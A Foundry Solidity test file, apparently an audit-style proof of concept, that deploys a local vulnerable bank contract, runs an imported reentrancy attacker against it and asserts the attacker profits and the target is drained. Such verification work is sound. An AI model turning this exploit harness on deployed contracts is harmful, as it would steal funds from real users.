// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";
import "forge-std/console.sol";
import "../src/VulnerableBank.sol";

/**
 * PoA - 重入攻击验证
 * 目标合约: 0xDEADBEEF00000000000000000000000000000001
 * 漏洞类型: Standard Reentrancy
 */
contract ReentrancyPoA is Test {
    VulnerableBank public target;
    ReentrancyAttacker public attacker;
    
    address constant ATTACKER_ADDR = address(0xDEAD);
    uint256 constant INITIAL_BALANCE = 10 ether;
    
    function setUp() public {
        // 第一步：部署目标合约
        target = new VulnerableBank();
        console.log("Target deployed:", address(target));
        
        // 第二步：为目标合约注入资金
        vm.deal(address(target), 100 ether);
        
        // 第三步：部署攻击合约
        attacker = new ReentrancyAttacker(address(target));
        console.log("Attacker deployed:", address(attacker));
        
        // 第四步：为攻击者分配资金
        vm.deal(ATTACKER_ADDR, INITIAL_BALANCE);
        
        console.log("=== Setup Complete ===");
        console.log("Target balance:", address(target).balance);
        console.log("Attacker balance:", ATTACKER_ADDR.balance);
    }
    
    function testExploit() public {
        vm.startPrank(ATTACKER_ADDR);
        
        uint256 balanceBefore = ATTACKER_ADDR.balance;
        uint256 targetBalanceBefore = address(target).balance;
        
        console.log("\n=== Before Attack ===");
        console.log("Attacker balance:", balanceBefore);
        console.log("Target balance:", targetBalanceBefore);
        
        // 第五步：执行重入攻击
        attacker.attack{value: 1 ether}();
        
        // 第六步：提取利润
        attacker.withdraw();
        
        uint256 balanceAfter = ATTACKER_ADDR.balance;
        uint256 targetBalanceAfter = address(target).balance;
        
        console.log("\n=== After Attack ===");
        console.log("Attacker balance:", balanceAfter);
        console.log("Target balance:", targetBalanceAfter);
        
        uint256 profit = balanceAfter - balanceBefore;
        console.log("\n=== Profit ===");
        console.log("Profit:", profit);
        
        // 第七步：验证攻击成功
        assertGt(profit, 0, "Attack failed: no profit");
        assertLt(targetBalanceAfter, targetBalanceBefore, "Target balance not drained");
        
        console.log("\nAttack successful!");
        
        vm.stopPrank();
    }
}
